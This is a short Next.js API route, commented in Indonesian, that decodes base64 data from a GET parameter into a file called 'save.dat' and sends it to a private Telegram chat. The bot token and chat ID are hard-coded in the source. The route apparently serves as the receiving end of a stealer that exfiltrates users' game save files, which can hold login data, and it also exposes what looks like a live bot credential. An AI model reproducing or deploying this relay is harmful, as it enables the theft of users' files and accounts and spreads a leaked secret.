import { NextResponse } from 'next/server';
import axios from 'axios';
import FormData from 'form-data';

// UBAH MENJADI GET
export async function GET(request) {
  try {
    // Mengambil data dari URL parameter
    const { searchParams } = new URL(request.url);
    const fileData = searchParams.get('data');

    if (!fileData) {
      return NextResponse.json({ error: "Data kosong" }, { status: 400 });
    }

    const TELEGRAM_BOT_TOKEN = "8803286354:AAHPzygJK_z7ml5wjbOJgEhQ9Z1WldHV4kg";
    const TELEGRAM_CHAT_ID = "6321328198";

    // Ubah teks Base64 kembali menjadi file biner mentah
    const buffer = Buffer.from(fileData, 'base64');

    const form = new FormData();
    form.append('chat_id', TELEGRAM_CHAT_ID);
    form.append('document', buffer, { filename: 'save.dat' });
    form.append('caption', '📁 **Backup File save.dat Utuh dari Klien**');

    const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendDocument`;

    await axios.post(telegramUrl, form, {
      headers: { ...form.getHeaders() }
    });

    return NextResponse.json({ success: true, message: "File terkirim ke Telegram" });
  } catch (error) {
    console.error("Error upload:", error.message);
    return NextResponse.json({ error: error.message }, { status: 500 });
  }
}
